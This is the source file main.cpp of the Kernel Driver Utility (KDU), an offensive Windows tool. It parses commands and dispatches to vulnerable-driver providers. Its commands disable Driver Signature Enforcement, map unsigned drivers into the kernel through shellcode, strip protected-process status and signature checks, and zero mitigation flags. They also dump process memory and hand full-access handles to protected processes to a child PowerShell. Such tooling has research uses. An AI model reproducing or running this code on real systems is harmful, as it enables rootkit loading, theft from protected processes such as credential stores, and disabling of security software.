/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2020 - 2026
*
*  TITLE:       MAIN.CPP
*
*  VERSION:     1.51
*
*  DATE:        20 Dec 2026
*
*  Hamakaze main logic and entrypoint.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"

//Indicates use of 5-level paging (LA57).
BOOL g_UseLA57 = FALSE;

#define CMD_LIST        L"-list"
#define CMD_LISTCSV     L"-listcsv"
#define CMD_SI          L"-diag"
#define CMD_PRV         L"-prv"
#define CMD_PM          L"-pm"
#define CMD_PM1         L"-pm1"
#define CMD_PM2         L"-pm2"
#define CMD_PMV         L"-pmv"
#define CMD_PSS         L"-pss"
#define CMD_PS          L"-ps"
#define CMD_PSE         L"-pse"
#define CMD_PSW         L"-psw"
#define CMD_PHO         L"-pho"
#define CMD_PHT         L"-pht"
#define CMD_PHC         L"-phc"
#define CMD_PHE         L"-phe"
#define CMD_DMP         L"-dmp"
#define CMD_DSE         L"-dse"
#define CMD_MAP         L"-map"
#define CMD_SCV         L"-scv"
#define CMD_TEST        L"-test"
#define CMD_RNG         L"-rng"

#define CMD_DRVNAME     L"-drvn"
#define CMD_DRVREG      L"-drvr"

#define T_KDUUSAGE   "[?] No valid parameters combination specified or command is not recognized, see Usage for help\r\n"\
                     "[?] Usage: kdu [Provider][Command]\r\n\n"\
                     "Parameters: \r\n"\
                     "kdu -list           - List available providers\r\n"\
                     "kdu -listcsv [file] - List available providers in CSV format, optionally write to file\r\n"\
                     "kdu -diag           - Run system diagnostic for troubleshooting\r\n"\
                     "kdu -prv id         - Optional, sets provider id to be used with rest of commands, default 0\r\n"\
                     "kdu -pm pid         - Overwrites Process MitigationsFlags1 and 2 with 0x0 for given pid\r\n"\
                     "kdu -pm1 pid        - Overwrites Process MitigationsFlags1 with 0x0 for given pid\r\n"\
                     "kdu -pm2 pid        - Overwrites Process MitigationsFlags2 with 0x0 for given pid\r\n"\
                     "kdu -pmv value      - Optional, custom hexadecimal value to write into process mitigation flags, only with -pm/-pm1/-pm2\r\n"\
                     "kdu -pss pid        - Disable DLL signature level for given pid\r\n"\
                     "kdu -ps pid         - Disable ProtectedProcess for given pid\r\n"\
                     "kdu -pse cmdline    - Launch program as PsProtectedSignerAntimalware-Light\r\n"\
                     "kdu -psw cmdline    - Launch program as PsProtectedSignerWinTcb-Light\r\n"\
                     "kdu -pho pid        - Open a Process Handle to the given pid, patches the handle to full access in case of stripping, sets inherit to true and starts a child process, powershell default\r\n"\
                     "kdu -pht            - Also open all threads in the given pid, patches the handles to with full access, only with -pho\r\n"\
                     "kdu -phc cmdline    - The command line of the new child process that inherits the full access process handle, only with -pho\r\n"\
                     "kdu -phe ppllevel   - The ppl level of the new child process, (none) 0-8 (max), only with -pho\r\n"\
                     "kdu -dmp pid        - Dump virtual memory of the given process\r\n"\
                     "kdu -dse value      - Write user defined value to the system DSE state flags\r\n"\
                     "kdu -map filename   - Map driver to the kernel and execute it entry point, this command have dependencies listed below\r\n"\
                     "-scv version        - Optional, select shellcode version, default 1\r\n"\
                     "-drvn name          - Driver object name (only valid for shellcode version 3)\r\n"\
                     "-drvr name          - Optional, driver registry key name (only valid for shellcode version 3)\r\n"

#define T_PRNTDEFAULT   "%s\r\n"


/*
* KDUValidateProcessId
*
* Purpose:
*
* Validate user supplied process id input.
*
*/
BOOL KDUValidateProcessId(
    _In_ ULONG_PTR ProcessId)
{
    if (ProcessId == 0 || ProcessId > ULONG_MAX) {

        supPrintfEvent(kduEventError,
            "[!] Invalid process id specified\r\n");

        return FALSE;

    }

    return TRUE;
}

/*
* KDUProcessDmpSwitch
*
* Purpose:
*
* Handle -dmp switch.
*
*/
INT KDUProcessDmpSwitch(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ HANDLE ProcessId)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;

    provContext = KDUProviderCreate(ProviderId,
        HvciEnabled,
        NtBuildNumber,
        KDU_SHELLCODE_NONE,
        ActionTypeDumpProcess);

    if (provContext) {
        retVal = KDUDumpProcessMemory(provContext, ProcessId);
        KDUProviderRelease(provContext);
    }

    return retVal;
}

/*
* KDUProcessPSEObjectSwitch
*
* Purpose:
*
* Handle -pse and -psw switch.
*
*/
INT KDUProcessPSEObjectSwitch(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ LPWSTR CommandLine,
    _In_ BOOL HighestSigner
)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;

    provContext = KDUProviderCreate(ProviderId,
        HvciEnabled,
        NtBuildNumber,
        KDU_SHELLCODE_NONE,
        ActionTypeDKOM);

    if (provContext) {
        retVal = KDURunCommandPPL(provContext, CommandLine, HighestSigner);
        KDUProviderRelease(provContext);
    }

    return retVal;
}

/*
* KDUQueryCustomMitigationValue
*
* Purpose:
*
* Query user supplied custom mitigation flags value from -pmv switch.
* Input is hexadecimal string, 0x prefix is optional.
*
* Return values:
*
* TRUE - custom value supplied and parsed, stored in MitigationValue, 
*        or no value specified (PS_NO_MITIGATIONS stored as default);
* FALSE - switch not present (PS_NO_MITIGATIONS stored as default).
*
*/
BOOL KDUQueryCustomMitigationValue(
    _Out_ ULONG* MitigationValue)
{
    WCHAR szValue[MAX_PATH];
    LPCWSTR stringParam;
    ULONG value = 0;
    ULONG i, length;
    INT digit;

    *MitigationValue = PS_NO_MITIGATIONS;

    RtlSecureZeroMemory(szValue, sizeof(szValue));

    if (!supGetCommandLineOption(CMD_PMV,
        TRUE,
        szValue,
        RTL_NUMBER_OF(szValue),
        NULL))
    {
        return TRUE;
    }

    stringParam = szValue;

    //
    // Optional 0x prefix.
    //
    if (stringParam[0] == L'0' && (stringParam[1] == L'x' || stringParam[1] == L'X'))
        stringParam += 2;

    length = (ULONG)_strlen(stringParam);

    if (length == 0 || length > 8) {

        supPrintfEvent(kduEventError,
            "[!] Invalid mitigation flags value, use hexadecimal value up to 8 digits, e.g. 0x00000020\r\n");

        return FALSE;

    }

    for (i = 0; i < length; i++) {

        digit = ntsupHexDigitToInt((UINT)stringParam[i]);

        if (digit < 0) {

            supPrintfEvent(kduEventError,
                "[!] Invalid mitigation flags value, use hexadecimal value, e.g. 0x00000020\r\n");

            return FALSE;

        }

        value = (value << 4) | (ULONG)digit;

    }

    printf_s("[+] Custom mitigation flags value: 0x%08lX\r\n", value);

    *MitigationValue = value;
    return TRUE;
}

/*
* KDUProcessPMObjectSwitch
*
* Purpose:
*
* Handle -pm(1,2) switches, mitigation flags value is parametrized through -pmv switch.
*
*/
INT KDUProcessPMObjectSwitch(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ ULONG_PTR ProcessId,
    _In_ INT TargetedFlags,
    _In_ ULONG PsNewMitigations
)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;

    provContext = KDUProviderCreate(ProviderId,
        HvciEnabled,
        NtBuildNumber,
        KDU_SHELLCODE_NONE,
        ActionTypeDKOM);

    if (provContext) {
        retVal = KDUUnmitigateProcess(provContext, ProcessId, PsNewMitigations, TargetedFlags);
        KDUProviderRelease(provContext);
    }

    return retVal;
}

/*
* KDUOpenProcessInheritHandle
*
* Purpose:
*
* Handle -pho switch.
*
*/
INT KDUOpenProcessInheritHandle(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ ULONG_PTR TargetProcessId,
    _In_ BOOL OpenThreads,
    _In_ ULONG_PTR PPLsigner,
    _In_ LPWSTR CommandLine
)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;

    provContext = KDUProviderCreate(ProviderId,
        HvciEnabled,
        NtBuildNumber,
        KDU_SHELLCODE_NONE,
        ActionTypeOpenProcessHandle);

    if (provContext) {
        retVal = KDURunCommandInheritee(provContext, CommandLine, TargetProcessId, OpenThreads, PPLsigner);
        KDUProviderRelease(provContext);
    }

    return retVal;
}

/*
* KDUProcessPSObjectSwitch
*
* Purpose:
*
* Handle -ps and -pss switch.
*
*/
INT KDUProcessPSObjectSwitch(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ ULONG_PTR ProcessId,
    _In_ PROTECTION_TYPE ProtectionType
)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;

    provContext = KDUProviderCreate(ProviderId,
        HvciEnabled,
        NtBuildNumber,
        KDU_SHELLCODE_NONE,
        ActionTypeDKOM);

    if (provContext) {

        PROTECTION_INFO protInfo = {};
        protInfo.ProtType = ProtectionType;

        if (ProtectionType == PPLProtection) {
            protInfo.Protection.PsProtection.Signer = PsProtectedSignerNone;
            protInfo.Protection.PsProtection.Type = PsProtectedTypeNone;
        }
        else if (ProtectionType == SectionSigningProtection) {
            protInfo.Protection.SectionSignature.SignatureLevel = CiLevelUnchecked;
        }
        retVal = KDUControlProcessProtections(provContext, ProcessId, &protInfo);
        KDUProviderRelease(provContext);
    }

    return retVal;
}

/*
* KDUProcessDSEFixSwitch
*
* Purpose:
*
* Handle -dse switch.
*
*/
INT KDUProcessDSEFixSwitch(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ ULONG DSEValue
)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;
    ULONG_PTR ciVarAddress;

    provContext = KDUProviderCreate(ProviderId,
        HvciEnabled,
        NtBuildNumber,
        KDU_SHELLCODE_NONE,
        ActionTypeDSECorruption);

    if (provContext) {

        if (provContext->Provider->Callbacks.ControlDSE) {

            ciVarAddress = KDUQueryCodeIntegrityVariableSymbol(NtBuildNumber);
            if (ciVarAddress == 0) {
                ciVarAddress = KDUQueryCodeIntegrityVariableAddress(NtBuildNumber);
            }

            if (ciVarAddress == 0) {

                supPrintfEvent(kduEventError,
                    "[!] Could not query system variable address, abort.\r\n");

            }
            else {

                retVal = provContext->Provider->Callbacks.ControlDSE(provContext,
                    DSEValue,
                    ciVarAddress);

            }

        }
        KDUProviderRelease(provContext);
    }

    return retVal;
}

/*
* KDUProcessDrvMapSwitch
*
* Purpose:
*
* Handle -map switch.
*
*/
INT KDUProcessDrvMapSwitch(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber,
    _In_ ULONG ProviderId,
    _In_ ULONG ShellVersion,
    _In_ LPWSTR DriverFileName,
    _In_opt_ LPWSTR DriverObjectName,
    _In_opt_ LPWSTR DriverRegistryPath
)
{
    INT retVal = 0;
    KDU_CONTEXT* provContext;

#ifdef _DEBUG
    supPrintfEvent(kduEventError,
        "[!] Debug Mode run, shellcode is unavailable, abort.\r\n");
    return ERROR_INVALID_ENVIRONMENT;
#endif

    if (!RtlDoesFileExists_U(DriverFileName)) {

        supPrintfEvent(kduEventError,
            "[!] Input file cannot be found, abort.\r\n");

        return 0;
    }

    printf_s("[*] Driver mapping using shellcode version: %lu\r\n", ShellVersion);

    if (ShellVersion == KDU_SHELLCODE_V3) {

        if (DriverObjectName == NULL) {

            supPrintfEvent(kduEventError, "[!] Driver object name is required when working with this shellcode\r\n"\
                "[?] Use the following commands to supply object name and optionally registry key name\r\n"\
                "\t-drvn [ObjectName] and/or\r\n"\
                "\t-drvr [ObjectKeyName]\r\n"\
                "\te.g. kdu -scv 3 -drvn MyName -map MyDriver.sys\r\n"
            );

            return 0;
        }
        else {
            printf_s("[+] Driver object name: \"%ws\"\r\n", DriverObjectName);
        }

        if (DriverRegistryPath) {
            printf_s("[+] Registry key name: \"%ws\"\r\n", DriverRegistryPath);
        }
        else {
            printf_s("[+] No driver registry key name specified, driver object name will be used instead\r\n");
        }

    }

    PVOID pvImage = NULL;
    NTSTATUS ntStatus = supLoadFileForMapping(DriverFileName, &pvImage);

    if ((!NT_SUCCESS(ntStatus)) || (pvImage == NULL)) {
        supShowHardError("[!] Error while loading input driver file", ntStatus);
        return 0;
    }
    else {
        printf_s("[+] Input driver file \"%ws\" loaded at 0x%p\r\n", DriverFileName, pvImage);

        provContext = KDUProviderCreate(ProviderId,
            HvciEnabled,
            NtBuildNumber,
            ShellVersion,
            ActionTypeMapDriver);

        if (provContext) {

            if (ShellVersion == KDU_SHELLCODE_V3) {

                if (DriverObjectName) {
                    ScCreateFixedUnicodeString(&provContext->DriverObjectName,
                        DriverObjectName);

                }

                //
                // Registry path name is optional.
                // If not specified we will assume its the same name as driver object.
                //
                if (DriverRegistryPath) {
                    ScCreateFixedUnicodeString(&provContext->DriverRegistryPath,
                        DriverRegistryPath);
                }

            }

            retVal = provContext->Provider->Callbacks.MapDriver(provContext, pvImage);
            KDUProviderRelease(provContext);
        }

        supHeapFree(pvImage);
    }

    return retVal;
}

/*
* KDUProcessCommandLine
*
* Purpose:
*
* Parse command line and do stuff.
*
*/
INT KDUProcessCommandLine(
    _In_ ULONG HvciEnabled,
    _In_ ULONG NtBuildNumber
)
{
    INT         retVal = 0;
    ULONG       providerId = KDU_PROVIDER_DEFAULT, dseValue = 0, paramLength = 0, shellVersion;
    ULONG_PTR   processId;
    LPWSTR      lpParam1, lpParam2;
    WCHAR       szParameter[MAX_PATH], szExtraParameter[MAX_PATH];

    FUNCTION_ENTER_MSG(__FUNCTION__);

    RtlSecureZeroMemory(szParameter, sizeof(szParameter));
    RtlSecureZeroMemory(szExtraParameter, sizeof(szExtraParameter));

    do {

#ifdef _DEBUG

        //
        // Test switches, never used/present in the release build.
        //

        if (supGetCommandLineOption(CMD_TEST,
            FALSE,
            NULL,
            0,
            NULL))
        {
            KDUTest();
            retVal = 1;
            break;
        }

        if (supGetCommandLineOption(CMD_RNG,
            FALSE,
            NULL,
            0,
            NULL))
        {
            DWORD dwKey = 0;
            if (supGenRandom((PBYTE)&dwKey, sizeof(DWORD))) {
                printf_s("[+] RNG: %lu\r\n", dwKey);
            }
            else {
                printf_s("[!] RNG failed\r\n");
            }
            retVal = 1;
            break;
        }

#endif
        //
        // List providers.
        //
        if (supGetCommandLineOption(CMD_LIST,
            FALSE,
            NULL,
            0,
            NULL))
        {
            KDUProvList();
            retVal = 1;
            break;
        }

        //
        // List providers in CSV format.
        //
        if (supGetCommandLineOption(CMD_LISTCSV,
            TRUE,
            szParameter,
            RTL_NUMBER_OF(szParameter),
            &paramLength))
        {
            lpParam1 = (paramLength != 0) ? szParameter : (LPWSTR)TEXT("output.txt");

            if (!KDUProvListCsv(lpParam1)) {
                supShowWin32Error("[!] Cannot generate providers CSV", GetLastError());
                retVal = 0;
            }
            else {
                WCHAR szFullPath[MAX_PATH + 1];

                RtlSecureZeroMemory(szFullPath, sizeof(szFullPath));

                if (GetFullPathName(lpParam1, RTL_NUMBER_OF(szFullPath), szFullPath, NULL) != 0)
                    printf_s("[+] CSV file %ws generated\r\n", szFullPath);
                else
                    printf_s("[+] CSV file %ws generated\r\n", lpParam1);

                retVal = 1;
                retVal = 1;
            }

            break;
        }

        //
        // List system information
        //
        if (supGetCommandLineOption(CMD_SI,
            FALSE,
            NULL,
            0,
            NULL))
        {
            KDUDiagStart();
            retVal = 1;
            break;
        }

        //
        // Select CVE provider.
        //
        if (supGetCommandLineOption(CMD_PRV,
            TRUE,
            szParameter,
            RTL_NUMBER_OF(szParameter),
            NULL))
        {
            providerId = _strtoul(szParameter);
            printf_s("[+] Selected provider: %lu\r\n", providerId);
        }

        //
        // Mutually exclusive commands.
        // -dse -map -ps
        //

        //
        // Check if -dse specified.
        //
        if (supGetCommandLineOption(CMD_DSE,
            TRUE,
            szParameter,
            RTL_NUMBER_OF(szParameter),
            NULL))
        {
            dseValue = _strtoul(szParameter);
            retVal = KDUProcessDSEFixSwitch(HvciEnabled,
                NtBuildNumber,
                providerId,
                dseValue);
        }
        else

            //
            // Check if -map specified.
            //
            if (supGetCommandLineOption(CMD_MAP,
                TRUE,
                szParameter,
                RTL_NUMBER_OF(szParameter),
                &paramLength))
            {
                if (paramLength == 0) {

                    supPrintfEvent(kduEventError,
                        "[!] Input file not specified\r\n");

                }
                else {

                    //
                    // Shell selection, -scv switch.
                    //
                    shellVersion = KDU_SHELLCODE_V1;

                    if (supGetCommandLineOption(CMD_SCV,
                        TRUE,
                        szExtraParameter,
                        RTL_NUMBER_OF(szExtraParameter),
                        NULL))
                    {
                        shellVersion = _strtoul(szExtraParameter);
                        if (shellVersion == 0 || shellVersion > KDU_SHELLCODE_VMAX) {

                            supPrintfEvent(kduEventError,
                                "[!] Unrecognized shellcode version %lu, default will be used (%lu)\r\n",
                                shellVersion,
                                KDU_SHELLCODE_V1);

                            shellVersion = KDU_SHELLCODE_V1;
                        }
                    }

                    WCHAR szDriverName[MAX_PATH], szDriverRegPath[MAX_PATH];

                    //
                    // Process extra DRVN/DRVR commands if present.
                    //
                    RtlSecureZeroMemory(szDriverName, sizeof(szDriverName));
                    paramLength = 0;
                    supGetCommandLineOption(CMD_DRVNAME,
                        TRUE,
                        szDriverName,
                        RTL_NUMBER_OF(szDriverName),
                        &paramLength);

                    lpParam1 = (paramLength != 0) ? szDriverName : NULL;

                    RtlSecureZeroMemory(szDriverRegPath, sizeof(szDriverRegPath));
                    paramLength = 0;
                    supGetCommandLineOption(CMD_DRVREG,
                        TRUE,
                        szDriverRegPath,
                        RTL_NUMBER_OF(szDriverRegPath),
                        &paramLength);

                    lpParam2 = (paramLength != 0) ? szDriverRegPath : NULL;

                    retVal = KDUProcessDrvMapSwitch(HvciEnabled,
                        NtBuildNumber,
                        providerId,
                        shellVersion,
                        szParameter,
                        lpParam1,
                        lpParam2);

                }
            }

            else

                //
                // Check if -ps specified.
                //
                if (supGetCommandLineOption(CMD_PS,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (KDUValidateProcessId(processId)) {
                        retVal = KDUProcessPSObjectSwitch(HvciEnabled,
                            NtBuildNumber,
                            providerId,
                            processId,
                            PPLProtection);
                    }
                }

                else if (supGetCommandLineOption(CMD_PSS,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (KDUValidateProcessId(processId)) {
                        retVal = KDUProcessPSObjectSwitch(HvciEnabled,
                            NtBuildNumber,
                            providerId,
                            processId,
                            SectionSigningProtection);
                    }
                }

                else if (supGetCommandLineOption(CMD_PM,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (KDUValidateProcessId(processId)) {

                        ULONG mitigationValue;
                        if (!KDUQueryCustomMitigationValue(&mitigationValue)) {
                            retVal = ERROR_INVALID_PARAMETER;
                            break;
                        }

                        retVal = KDUProcessPMObjectSwitch(HvciEnabled,
                            NtBuildNumber,
                            providerId,
                            processId,
                            PS_MITIGATION_FLAGS1 | PS_MITIGATION_FLAGS2,
                            mitigationValue);
                    }
                }

                else if (supGetCommandLineOption(CMD_PM1,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (KDUValidateProcessId(processId)) {

                        ULONG mitigationValue;
                        if (!KDUQueryCustomMitigationValue(&mitigationValue)) {
                            retVal = ERROR_INVALID_PARAMETER;
                            break;
                        }

                        retVal = KDUProcessPMObjectSwitch(HvciEnabled,
                            NtBuildNumber,
                            providerId,
                            processId,
                            PS_MITIGATION_FLAGS1,
                            mitigationValue);
                    }
                }

                else if (supGetCommandLineOption(CMD_PM2,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (KDUValidateProcessId(processId)) {

                        ULONG mitigationValue;
                        if (!KDUQueryCustomMitigationValue(&mitigationValue)) {
                            retVal = ERROR_INVALID_PARAMETER;
                            break;
                        }

                        retVal = KDUProcessPMObjectSwitch(HvciEnabled,
                            NtBuildNumber,
                            providerId,
                            processId,
                            PS_MITIGATION_FLAGS2,
                            mitigationValue);
                    }
                }

                else if (supGetCommandLineOption(CMD_PSE,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    retVal = KDUProcessPSEObjectSwitch(HvciEnabled,
                        NtBuildNumber,
                        providerId,
                        szParameter,
                        FALSE);
                }

                else if (supGetCommandLineOption(CMD_PSW,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    retVal = KDUProcessPSEObjectSwitch(HvciEnabled,
                        NtBuildNumber,
                        providerId,
                        szParameter,
                        TRUE);
                }

                else if (supGetCommandLineOption(CMD_PHO,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (!KDUValidateProcessId(processId))
                        break;

                    WCHAR szCmdLine[MAX_PATH] = { 0 };
                    _strcpy(szCmdLine, POWERSHELL_EXE); // default command line

                    ULONG_PTR pplSigner = 0;
                    BOOL openThreads = FALSE;

                    if (supGetCommandLineOption(CMD_PHT,
                        FALSE,
                        NULL,
                        0,
                        NULL))
                    {
                        openThreads = TRUE;
                    }

                    if (supGetCommandLineOption(CMD_PHC,
                        TRUE,
                        szParameter,
                        RTL_NUMBER_OF(szParameter),
                        NULL))
                    {
                        _strcpy(szCmdLine, szParameter);
                    }

                    if (supGetCommandLineOption(CMD_PHE,
                        TRUE,
                        szParameter,
                        RTL_NUMBER_OF(szParameter),
                        NULL))
                    {
                        pplSigner = strtou64(szParameter);
                        if (pplSigner > PsProtectedSignerApp) {
                            supPrintfEvent(kduEventError,
                                "[!] Unsupported PPL signer level for Open Process Handle\r\n");
                            retVal = ERROR_INVALID_PARAMETER;
                            break;
                        }
                    }

                    retVal = KDUOpenProcessInheritHandle(HvciEnabled,
                        NtBuildNumber,
                        providerId,
                        processId,
                        openThreads,
                        pplSigner,
                        szCmdLine);
                }

                else if (supGetCommandLineOption(CMD_DMP,
                    TRUE,
                    szParameter,
                    RTL_NUMBER_OF(szParameter),
                    NULL))
                {
                    processId = strtou64(szParameter);
                    if (KDUValidateProcessId(processId)) {
                        retVal = KDUProcessDmpSwitch(HvciEnabled,
                            NtBuildNumber,
                            providerId,
                            (HANDLE)processId);
                    }
                }

                else {
                    //
                    // Nothing set, show help.
                    //
                    printf_s(T_PRNTDEFAULT, T_KDUUSAGE);
                }

    } while (FALSE);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return retVal;
}

/*
* KDUMain
*
* Purpose:
*
* KDU main.
*
*/
int KDUMain()
{
    INT iResult = 0;
    BOOLEAN bVBSRunning;
    BOOLEAN bHVCIRunning;
    BOOLEAN bHVCIStrict;
    BOOLEAN bSecureBoot;
    OSVERSIONINFO osv;
    CHAR szVersion[100];

#ifdef _DEBUG
    supPrintfEvent(kduEventWarning, "[!] Debug Mode Run, several features (like a shellcode proper generation) will be unavailable\r\n");
#endif

    FUNCTION_ENTER_MSG(__FUNCTION__);

    do {

        CHAR vendorString[0x20];

        RtlFillMemory(vendorString, sizeof(vendorString), 0);
        GET_CPU_VENDOR_STRING(vendorString);
        printf_s("[*] CPU vendor string: %s\r\n", vendorString);

        g_UseLA57 = supIsLA57Enabled();
        if (g_UseLA57) {
            printf_s("[*] LA57 enabled\r\n");
        }

        RtlSecureZeroMemory(&osv, sizeof(osv));
        osv.dwOSVersionInfoSize = sizeof(osv);
        RtlGetVersion((PRTL_OSVERSIONINFOW)&osv);
        if (osv.dwBuildNumber < NT_WIN7_RTM) {
            supPrintfEvent(kduEventError,
                "[!] Unsupported WinNT version\r\n");

            iResult = ERROR_UNKNOWN_REVISION;
            break;
        }

        if (!ntsupUserIsFullAdmin()) {
            supPrintfEvent(kduEventError, "[!] Administrator privileges are required to continue.\r\n"\
                "[!] Verify that you have sufficient privileges and you are not running program under any compatibility layer.\r\n");
            iResult = ERROR_PRIVILEGE_NOT_HELD;
            break;
        }

        StringCchPrintfA(szVersion, 100,
            "[*] Windows version: %u.%u build %u",
            osv.dwMajorVersion,
            osv.dwMinorVersion,
            osv.dwBuildNumber);

        printf_s(T_PRNTDEFAULT, szVersion);

        if (supQuerySecureBootState(&bSecureBoot)) {
            printf_s("[*] SecureBoot is %sbled on this machine\r\n", bSecureBoot ? "ena" : "disa");
        }

        //
        // Providers maybe *not* HVCI compatible.
        //
        if (supQueryVBSState(&bVBSRunning, &bHVCIRunning, &bHVCIStrict)) {
            supPrintfEvent(kduEventInformation, "[*] Virtualization-based security: %s\r\n", bVBSRunning ? "Running" : "Not configured");
            supPrintfEvent(kduEventInformation, "[*] Hypervisor enforced Code Integrity running: %s\r\n", bHVCIRunning ? "Yes" : "Not configured");
        }

        SYSTEM_CODEINTEGRITY_INFORMATION ciPolicy;
        ULONG dummy = 0;
        BOOL hvciActive = FALSE;

        ciPolicy.Length = sizeof(ciPolicy);
        ciPolicy.CodeIntegrityOptions = 0;
        if (NT_SUCCESS(NtQuerySystemInformation(
            SystemCodeIntegrityInformation,
            &ciPolicy,
            sizeof(ciPolicy),
            &dummy)))
        {
            if (ciPolicy.CodeIntegrityOptions & CODEINTEGRITY_OPTION_TESTSIGN)
                printf_s("[*] Test Mode ENABLED\r\n");

            if (ciPolicy.CodeIntegrityOptions & CODEINTEGRITY_OPTION_DEBUGMODE_ENABLED)
                printf_s("[*] Debug Mode ENABLED\r\n");

            if (ciPolicy.CodeIntegrityOptions & CODEINTEGRITY_OPTION_HVCI_KMCI_ENABLED) {
                hvciActive = TRUE;
                printf_s("[*] HVCI KMCI ENABLED\r\n");
            }

            if (ciPolicy.CodeIntegrityOptions & CODEINTEGRITY_OPTION_WHQL_ENFORCEMENT_ENABLED)
                printf_s("[*] WHQL enforcement ENABLED\r\n");

        }

        if (osv.dwBuildNumber >= NT_WIN10_REDSTONE5) {
            BOOL bEnabled = FALSE;
            if (supDetectMsftBlockList(&bEnabled, FALSE, osv.dwBuildNumber, hvciActive)) {
                printf_s("[+] MSFT Driver block list is %sbled\r\n", (bEnabled) ? "ena" : "disa");
            }
        }

        iResult = KDUProcessCommandLine(bHVCIRunning, osv.dwBuildNumber);

    } while (FALSE);

    FUNCTION_LEAVE_MSG(__FUNCTION__);

    return iResult;
}

/*
* KDUIntroBanner
*
* Purpose:
*
* Display general KDU version info.
*
*/
VOID KDUIntroBanner()
{
    IMAGE_NT_HEADERS* ntHeaders = RtlImageNtHeader(NtCurrentPeb()->ImageBaseAddress);

    printf_s("[#] Kernel Driver Utility v%lu.%lu.%lu (build %lu) started, (c)2020 - %lu KDU Project\r\n"\
        "[#] Built at %s, header checksum 0x%lX\r\n"\
        "[#] Supported x64 OS : Windows 7 and above\r\n",
        KDU_VERSION_MAJOR,
        KDU_VERSION_MINOR,
        KDU_VERSION_REVISION,
        KDU_VERSION_BUILD,
        KDU_COPYRIGHT_YEAR,
        __TIMESTAMP__,
        (ntHeaders != NULL) ? ntHeaders->OptionalHeader.CheckSum : 0);
}

/*
* KDUCheckAnotherInstance
*
* Purpose:
*
* Check if there is another instance running.
*
*/
UINT KDUCheckAnotherInstance()
{
    HANDLE mutantHandle;
    WCHAR szObject[MAX_PATH + 1];
    WCHAR szName[128];

    OBJECT_ATTRIBUTES obja;
    UNICODE_STRING usName;

    RtlSecureZeroMemory(szName, sizeof(szName));
    RtlSecureZeroMemory(szObject, sizeof(szObject));

    supGenerateSharedObjectName(KDU_SYNC_MUTANT, (LPWSTR)&szName);

    StringCchPrintf(szObject,
        MAX_PATH,
        L"\\BaseNamedObjects\\%ws",
        szName);

    RtlInitUnicodeString(&usName, szObject);
    InitializeObjectAttributes(&obja, &usName, OBJ_CASE_INSENSITIVE, NULL, NULL);
    NTSTATUS status = NtCreateMutant(&mutantHandle, MUTANT_ALL_ACCESS, &obja, FALSE);

    if (status == STATUS_OBJECT_NAME_COLLISION) {
        //
        // Mutant already exists, another KDU instance is running.
        //
        return ERROR_ALREADY_EXISTS;
    }

    //
    // Deliberately keep mutantHandle open without closing it.
    // The mutant must stay alive for the whole process lifetime,
    // otherwise subsequent instances won't detect this one.
    // The operating system releases the mutant at process exit.
    //
    return 0;
}

/*
* main
*
* Purpose:
*
* Program entry point.
*
*/
int main()
{
    HeapSetInformation(NULL, HeapEnableTerminationOnCorruption, NULL, 0);
    KDUIntroBanner();

    int retVal = KDUCheckAnotherInstance();

    if (retVal != ERROR_ALREADY_EXISTS) {

        __try {
            retVal = KDUMain();
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {
            printf_s("[!] Unhandled exception 0x%lx\r\n", GetExceptionCode());
            return -1;
        }

    }
    else {
        supPrintfEvent(kduEventError,
            "[!] Another instance is running, close it before\r\n");
    }

    printf_s("[+] Return value: %d. Bye-bye!\r\n", retVal);
    return retVal;
}
